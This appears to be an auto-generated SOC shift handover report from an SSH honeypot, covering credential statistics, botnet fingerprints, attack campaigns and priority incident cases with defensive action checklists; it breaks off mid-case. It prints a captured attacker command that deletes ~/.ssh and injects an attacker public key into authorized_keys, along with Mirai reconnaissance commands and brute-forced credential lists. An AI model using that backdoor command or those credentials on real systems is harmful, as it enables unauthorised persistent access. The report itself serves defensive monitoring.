# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-06 |
| **Generated At** | 2026-12-06T19:40:30Z |
| **Shift Time** | 19:40 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **392** |
| Confirmed Threats | **334** |
| False Positives Filtered | **58** (14.8%) |
| Unique Attacker IPs | **217** |
| Countries of Origin | **47** |
| High Severity Cases | **165** |
| Medium Severity Cases | **1** |
| Low Severity Cases | **226** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **8241** |
| Unique Credential Pairs | **7171** |
| Unique Usernames | **899** |
| Unique Passwords | **6702** |
| Successful Auth Pairs | **7274** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 6000 |
| `nick` | 47 |
| `ajin` | 45 |
| `user` | 32 |
| `support` | 31 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 230 |
| `1234` | 206 |
| `123` | 65 |
| `admin` | 34 |
| `12345678` | 34 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `support` | `support` | 30 |
| `sshd` | `admin` | 24 |
| `Sujan` | `masGdokM1` | 24 |
| `root` | `abcd1234` | 16 |
| `root` | `123456` | 14 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `root` | `19860820` | `202.139.199.93` | 2026-12-06T02:55:06 |
| `root` | `haohaohao` | `202.139.199.93` | 2026-12-06T02:55:09 |
| `root` | `19860606` | `202.139.199.93` | 2026-12-06T02:55:12 |
| `root` | `aaaassss` | `202.139.199.93` | 2026-12-06T02:55:14 |
| `root` | `19840420` | `202.139.199.93` | 2026-12-06T02:55:17 |
| `root` | `19851007` | `202.139.199.93` | 2026-12-06T02:55:20 |
| `root` | `19870112` | `202.139.199.93` | 2026-12-06T02:55:23 |
| `root` | `19870609` | `202.139.199.93` | 2026-12-06T02:55:25 |
| `root` | `19870622` | `202.139.199.93` | 2026-12-06T02:55:28 |
| `root` | `19890806` | `202.139.199.93` | 2026-12-06T02:55:31 |
| `root` | `19880123` | `202.139.199.93` | 2026-12-06T02:55:33 |
| `root` | `33445566` | `202.139.199.93` | 2026-12-06T02:55:36 |
| `root` | `19851209` | `202.139.199.93` | 2026-12-06T02:55:38 |
| `root` | `19831228` | `202.139.199.93` | 2026-12-06T02:55:41 |
| `root` | `19850105` | `202.139.199.93` | 2026-12-06T02:55:44 |
| `root` | `19821011` | `202.139.199.93` | 2026-12-06T02:55:46 |
| `root` | `19880209` | `202.139.199.93` | 2026-12-06T02:55:49 |
| `root` | `19860924` | `202.139.199.93` | 2026-12-06T02:55:52 |
| `root` | `chenfeng` | `202.139.199.93` | 2026-12-06T02:55:54 |
| `root` | `19870907` | `202.139.199.93` | 2026-12-06T02:55:57 |
_… 7254 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **392** |
| Sessions with Fingerprint | **26** |
| Unique HASSH Fingerprints | **26** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 150 |
| libssh | 23 |
| Paramiko (Python) | 14 |
| Unknown | 7 |
| OpenSSH | 3 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `16443846184e...` | Generic scanner | 59 | 45 |
| `2ec37a7cc8da...` | Mirai/variant | 29 | 5 |
| `7d01d047ace6...` | Mirai/variant | 25 | 4 |
| `d6729b7f2442...` | Mirai/variant | 12 | 12 |
| `03a80b21afa8...` | Modern SSH client | 11 | 4 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `16443846184e...` | Go SSH scanner | 59 | 45 | Generic scanner |
| `2ec37a7cc8da...` | Go SSH scanner | 29 | 5 | Mirai/variant |
| `7d01d047ace6...` | Go SSH scanner | 25 | 4 | Mirai/variant |
| `d6729b7f2442...` | Paramiko (Python) | 12 | 12 | Mirai/variant |
| `03a80b21afa8...` | libssh | 11 | 4 | Modern SSH client |
| `eff4c24daffc...` | Go SSH scanner | 9 | 1 | Modern SSH client |
| `f555226df196...` | libssh | 9 | 5 | Mirai/variant |
| `95420f9d932d...` | Go SSH scanner | 7 | 7 | — |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **39** |
| Campaign Clusters | **2** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1083, T1082, T1592, T1105` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 13 | 8 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
echo SHELL_TEST
```
```
/bin/busybox not_a_real_applet_xyz 2>&1
```
```
cat /proc 2>&1
```
```
./ 2>&1
```
```
uname -a 2>&1
```
Source IPs: `83.168.110.147`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
Source IPs: `49.37.214.53`, `186.96.158.180`, `172.190.216.105`, `172.190.13.234`, `49.64.85.138`, `172.190.220.228`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **217** |
| Unique ASNs | **86** |
| High-Risk ASNs | **70** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 54 | HIGH |
| `AS14618` | Amazon.com, Inc. | 21 | HIGH |
| `AS4766` | Korea Telecom | 8 | HIGH |
| `AS15169` | Google LLC | 6 | HIGH |
| `AS8075` | Microsoft Corporation | 6 | HIGH |
| `AS396982` | Google LLC | 5 | LOW |
| `AS398324` | Censys, Inc. | 5 | HIGH |
| `AS14061` | DigitalOcean, LLC | 4 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (161)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-f6fa9f039899

| Field | Detail |
|---|---|
| **Source IP** | `202.139.199[.]93` |
| **First Seen** | 2026-12-06 02:55 |
| **Last Seen** | 2026-12-06 02:55 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo -e "\x6F\x6B"` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 02:55:05` | `cowrie.session.connect` |
| `2026-12-06 02:55:05` | `cowrie.client.version` |
| `2026-12-06 02:55:05` | `cowrie.client.kex` |
| `2026-12-06 02:55:06` | `cowrie.login.success` |
| `2026-12-06 02:55:08` | `cowrie.session.params` |
| `2026-12-06 02:55:08` | `cowrie.command.input` |
| `2026-12-06 02:55:08` | `cowrie.log.closed` |
| `2026-12-06 02:55:08` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `202.139.199[.]93` to AbuseIPDB if not already reported
- [ ] Block `202.139.199[.]93` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-b512d3f94a6f

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-12-06 02:56 |
| **Last Seen** | 2026-12-06 02:56 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 02:56:55` | `cowrie.session.connect` |
| `2026-12-06 02:56:55` | `cowrie.client.version` |
| `2026-12-06 02:56:55` | `cowrie.client.kex` |
| `2026-12-06 02:56:55` | `cowrie.login.success` |
| `2026-12-06 02:56:56` | `cowrie.direct-tcpip.request` |
| `2026-12-06 02:56:56` | `cowrie.direct-tcpip.data` |
| `2026-12-06 02:56:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e3c915a25c0e

| Field | Detail |
|---|---|
| **Source IP** | `80.94.95[.]118` |
| **First Seen** | 2026-12-06 02:57 |
| **Last Seen** | 2026-12-06 02:57 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 02:57:21` | `cowrie.session.connect` |
| `2026-12-06 02:57:21` | `cowrie.client.version` |
| `2026-12-06 02:57:21` | `cowrie.client.kex` |
| `2026-12-06 02:57:21` | `cowrie.login.success` |
| `2026-12-06 02:57:21` | `cowrie.direct-tcpip.request` |
| `2026-12-06 02:57:21` | `cowrie.direct-tcpip.ja4` |
| `2026-12-06 02:57:21` | `cowrie.direct-tcpip.data` |
| `2026-12-06 02:57:21` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `80.94.95[.]118` to AbuseIPDB if not already reported
- [ ] Block `80.94.95[.]118` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-84d5d9b45f26

| Field | Detail |
|---|---|
| **Source IP** | `138.226.239[.]233` |
| **First Seen** | 2026-12-06 02:57 |
| **Last Seen** | 2026-12-06 02:57 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 02:57:22` | `cowrie.session.connect` |
| `2026-12-06 02:57:22` | `cowrie.client.version` |
| `2026-12-06 02:57:22` | `cowrie.client.kex` |
| `2026-12-06 02:57:22` | `cowrie.login.success` |
| `2026-12-06 02:57:22` | `cowrie.direct-tcpip.request` |
| `2026-12-06 02:57:23` | `cowrie.direct-tcpip.ja4` |
| `2026-12-06 02:57:23` | `cowrie.direct-tcpip.data` |
| `2026-12-06 02:57:23` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `138.226.239[.]233` to AbuseIPDB if not already reported
- [ ] Block `138.226.239[.]233` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-fb84379e364e

| Field | Detail |
|---|---|
| **Source IP** | `77.90.185[.]29` |
| **First Seen** | 2026-12-06 02:57 |
| **Last Seen** | 2026-12-06 02:57 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 02:57:38` | `cowrie.session.connect` |
| `2026-12-06 02:57:38` | `cowrie.client.version` |
| `2026-12-06 02:57:38` | `cowrie.client.kex` |
| `2026-12-06 02:57:38` | `cowrie.login.success` |
| `2026-12-06 02:57:38` | `cowrie.direct-tcpip.request` |
| `2026-12-06 02:57:39` | `cowrie.direct-tcpip.ja4` |
| `2026-12-06 02:57:39` | `cowrie.direct-tcpip.data` |
| `2026-12-06 02:57:39` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.90.185[.]29` to AbuseIPDB if not already reported
- [ ] Block `77.90.185[.]29` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bd6928ae327b

| Field | Detail |
|---|---|
| **Source IP** | `144.22.238[.]238` |
| **First Seen** | 2026-12-06 03:29 |
| **Last Seen** | 2026-12-06 03:29 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 03:29:05` | `cowrie.session.connect` |
| `2026-12-06 03:29:05` | `cowrie.client.version` |
| `2026-12-06 03:29:05` | `cowrie.client.kex` |
| `2026-12-06 03:29:06` | `cowrie.login.success` |
| `2026-12-06 03:29:06` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `144.22.238[.]238` to AbuseIPDB if not already reported
- [ ] Block `144.22.238[.]238` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f2662b47e85c

| Field | Detail |
|---|---|
| **Source IP** | `35.206.135[.]88` |
| **First Seen** | 2026-12-06 03:47 |
| **Last Seen** | 2026-12-06 03:47 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 03:47:54` | `cowrie.session.connect` |
| `2026-12-06 03:47:54` | `cowrie.login.success` |
| `2026-12-06 03:47:54` | `cowrie.session.params` |
| `2026-12-06 03:47:54` | `cowrie.command.input` |
| `2026-12-06 03:47:54` | `cowrie.command.input` |
| `2026-12-06 03:47:54` | `cowrie.command.failed` |
| `2026-12-06 03:47:54` | `cowrie.command.input` |
| `2026-12-06 03:47:54` | `cowrie.command.failed` |
| `2026-12-06 03:47:54` | `cowrie.command.input` |
| `2026-12-06 03:47:54` | `cowrie.log.closed` |
| `2026-12-06 03:47:54` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.135[.]88` to AbuseIPDB if not already reported
- [ ] Block `35.206.135[.]88` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-cff0f435d755

| Field | Detail |
|---|---|
| **Source IP** | `202.139.199[.]93` |
| **First Seen** | 2026-12-06 04:00 |
| **Last Seen** | 2026-12-06 04:00 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `echo -e "\x6F\x6B"` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:00:01` | `cowrie.session.connect` |
| `2026-12-06 04:00:01` | `cowrie.client.version` |
| `2026-12-06 04:00:01` | `cowrie.client.kex` |
| `2026-12-06 04:00:02` | `cowrie.login.success` |
| `2026-12-06 04:00:03` | `cowrie.session.params` |
| `2026-12-06 04:00:03` | `cowrie.command.input` |
| `2026-12-06 04:00:03` | `cowrie.log.closed` |
| `2026-12-06 04:00:03` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `202.139.199[.]93` to AbuseIPDB if not already reported
- [ ] Block `202.139.199[.]93` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-167ae657f3af

| Field | Detail |
|---|---|
| **Source IP** | `216.226.76[.]20` |
| **First Seen** | 2026-12-06 04:00 |
| **Last Seen** | 2026-12-06 04:00 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/153.0.0[.]0 Safari/537.36, Accept: */*, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:00:22` | `cowrie.session.connect` |
| `2026-12-06 04:00:22` | `cowrie.login.success` |
| `2026-12-06 04:00:23` | `cowrie.session.params` |
| `2026-12-06 04:00:23` | `cowrie.command.input` |
| `2026-12-06 04:00:23` | `cowrie.command.input` |
| `2026-12-06 04:00:23` | `cowrie.command.failed` |
| `2026-12-06 04:00:23` | `cowrie.command.input` |
| `2026-12-06 04:00:23` | `cowrie.command.failed` |
| `2026-12-06 04:00:23` | `cowrie.command.input` |
| `2026-12-06 04:00:23` | `cowrie.log.closed` |
| `2026-12-06 04:00:23` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `216.226.76[.]20` to AbuseIPDB if not already reported
- [ ] Block `216.226.76[.]20` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-53fa417eeef1

| Field | Detail |
|---|---|
| **Source IP** | `35.210.252[.]214` |
| **First Seen** | 2026-12-06 04:01 |
| **Last Seen** | 2026-12-06 04:01 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:01:37` | `cowrie.session.connect` |
| `2026-12-06 04:01:37` | `cowrie.login.success` |
| `2026-12-06 04:01:38` | `cowrie.session.params` |
| `2026-12-06 04:01:38` | `cowrie.command.input` |
| `2026-12-06 04:01:38` | `cowrie.command.input` |
| `2026-12-06 04:01:38` | `cowrie.command.failed` |
| `2026-12-06 04:01:38` | `cowrie.command.input` |
| `2026-12-06 04:01:38` | `cowrie.command.failed` |
| `2026-12-06 04:01:38` | `cowrie.command.input` |
| `2026-12-06 04:01:38` | `cowrie.log.closed` |
| `2026-12-06 04:01:38` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.252[.]214` to AbuseIPDB if not already reported
- [ ] Block `35.210.252[.]214` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-adc1467fa2ea

| Field | Detail |
|---|---|
| **Source IP** | `66.116.253[.]148` |
| **First Seen** | 2026-12-06 04:05 |
| **Last Seen** | 2026-12-06 04:05 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:05:57` | `cowrie.session.connect` |
| `2026-12-06 04:05:57` | `cowrie.client.version` |
| `2026-12-06 04:05:57` | `cowrie.client.kex` |
| `2026-12-06 04:05:57` | `cowrie.login.success` |
| `2026-12-06 04:05:58` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `66.116.253[.]148` to AbuseIPDB if not already reported
- [ ] Block `66.116.253[.]148` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e23490cd93c9

| Field | Detail |
|---|---|
| **Source IP** | `35.210.237[.]56` |
| **First Seen** | 2026-12-06 04:09 |
| **Last Seen** | 2026-12-06 04:09 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:09:41` | `cowrie.session.connect` |
| `2026-12-06 04:09:41` | `cowrie.client.version` |
| `2026-12-06 04:09:41` | `cowrie.client.kex` |
| `2026-12-06 04:09:44` | `cowrie.login.success` |
| `2026-12-06 04:09:44` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.237[.]56` to AbuseIPDB if not already reported
- [ ] Block `35.210.237[.]56` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-566d8ebb26e3

| Field | Detail |
|---|---|
| **Source IP** | `148.153.56[.]174` |
| **First Seen** | 2026-12-06 04:13 |
| **Last Seen** | 2026-12-06 04:13 |
| **Session Duration** | 15s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:13:41` | `cowrie.session.connect` |
| `2026-12-06 04:13:41` | `cowrie.login.success` |
| `2026-12-06 04:13:42` | `cowrie.session.params` |
| `2026-12-06 04:13:42` | `cowrie.command.input` |
| `2026-12-06 04:13:56` | `cowrie.log.closed` |
| `2026-12-06 04:13:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `148.153.56[.]174` to AbuseIPDB if not already reported
- [ ] Block `148.153.56[.]174` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-348318b8638d

| Field | Detail |
|---|---|
| **Source IP** | `35.210.216[.]137` |
| **First Seen** | 2026-12-06 04:23 |
| **Last Seen** | 2026-12-06 04:23 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0[.]0 Safari/537.36, Accept-Encoding: gzip, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:23:46` | `cowrie.session.connect` |
| `2026-12-06 04:23:46` | `cowrie.login.success` |
| `2026-12-06 04:23:47` | `cowrie.session.params` |
| `2026-12-06 04:23:47` | `cowrie.command.input` |
| `2026-12-06 04:23:47` | `cowrie.command.input` |
| `2026-12-06 04:23:47` | `cowrie.command.failed` |
| `2026-12-06 04:23:47` | `cowrie.command.input` |
| `2026-12-06 04:23:47` | `cowrie.command.failed` |
| `2026-12-06 04:23:47` | `cowrie.command.input` |
| `2026-12-06 04:23:47` | `cowrie.log.closed` |
| `2026-12-06 04:23:47` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.216[.]137` to AbuseIPDB if not already reported
- [ ] Block `35.210.216[.]137` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a2d08048b703

| Field | Detail |
|---|---|
| **Source IP** | `35.210.153[.]60` |
| **First Seen** | 2026-12-06 04:28 |
| **Last Seen** | 2026-12-06 04:28 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:28:38` | `cowrie.session.connect` |
| `2026-12-06 04:28:38` | `cowrie.client.version` |
| `2026-12-06 04:28:39` | `cowrie.client.kex` |
| `2026-12-06 04:28:41` | `cowrie.login.success` |
| `2026-12-06 04:28:41` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.153[.]60` to AbuseIPDB if not already reported
- [ ] Block `35.210.153[.]60` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-db90d91cf2f2

| Field | Detail |
|---|---|
| **Source IP** | `43.167.195[.]142` |
| **First Seen** | 2026-12-06 04:31 |
| **Last Seen** | 2026-12-06 04:31 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:31:46` | `cowrie.session.connect` |
| `2026-12-06 04:31:46` | `cowrie.client.version` |
| `2026-12-06 04:31:47` | `cowrie.client.kex` |
| `2026-12-06 04:31:47` | `cowrie.login.success` |
| `2026-12-06 04:31:48` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `43.167.195[.]142` to AbuseIPDB if not already reported
- [ ] Block `43.167.195[.]142` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-853d60d451a2

| Field | Detail |
|---|---|
| **Source IP** | `220.76.82[.]123` |
| **First Seen** | 2026-12-06 04:31 |
| **Last Seen** | 2026-12-06 04:33 |
| **Session Duration** | 116s |
| **Login Attempts** | 2 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `/ip cloud print, ifconfig, uname -a, cat /proc/cpuinfo, ps | grep '[Mm]iner'` |
| **TTPs (MITRE)** | T1057 · T1078 · T1083 · T1110.001 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:31:48` | `cowrie.session.connect` |
| `2026-12-06 04:31:48` | `cowrie.client.version` |
| `2026-12-06 04:31:48` | `cowrie.client.kex` |
| `2026-12-06 04:31:51` | `cowrie.login.failed` |
| `2026-12-06 04:31:52` | `cowrie.login.success` |
| `2026-12-06 04:31:54` | `cowrie.session.params` |
| `2026-12-06 04:31:54` | `cowrie.command.input` |
| `2026-12-06 04:31:54` | `cowrie.command.failed` |
| `2026-12-06 04:31:54` | `cowrie.log.closed` |
| `2026-12-06 04:31:55` | `cowrie.session.params` |
| `2026-12-06 04:31:55` | `cowrie.command.input` |
| `2026-12-06 04:31:55` | `cowrie.log.closed` |
| `2026-12-06 04:31:56` | `cowrie.session.params` |
| `2026-12-06 04:31:56` | `cowrie.command.input` |
| `2026-12-06 04:31:57` | `cowrie.log.closed` |
| … | _19 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `220.76.82[.]123` to AbuseIPDB if not already reported
- [ ] Block `220.76.82[.]123` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-faee0b350186

| Field | Detail |
|---|---|
| **Source IP** | `176.53.159[.]196` |
| **First Seen** | 2026-12-06 04:38 |
| **Last Seen** | 2026-12-06 04:38 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TCP Tunnel** | ⚠️ `cowrie.direct-tcpip` — port forwarding / proxy attempt |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:38:30` | `cowrie.session.connect` |
| `2026-12-06 04:38:30` | `cowrie.client.version` |
| `2026-12-06 04:38:30` | `cowrie.client.kex` |
| `2026-12-06 04:38:31` | `cowrie.login.success` |
| `2026-12-06 04:38:31` | `cowrie.direct-tcpip.request` |
| `2026-12-06 04:38:31` | `cowrie.direct-tcpip.data` |
| `2026-12-06 04:38:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `176.53.159[.]196` to AbuseIPDB if not already reported
- [ ] Block `176.53.159[.]196` at perimeter firewall / security group
- [ ] Investigate TCP tunnel target — port forwarding via honeypot
- [ ] Confirm tunnel target is not internal infrastructure
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1cd2239f7737

| Field | Detail |
|---|---|
| **Source IP** | `129.121.75[.]215` |
| **First Seen** | 2026-12-06 04:39 |
| **Last Seen** | 2026-12-06 04:39 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-06 04:39:25` | `cowrie.session.connect` |
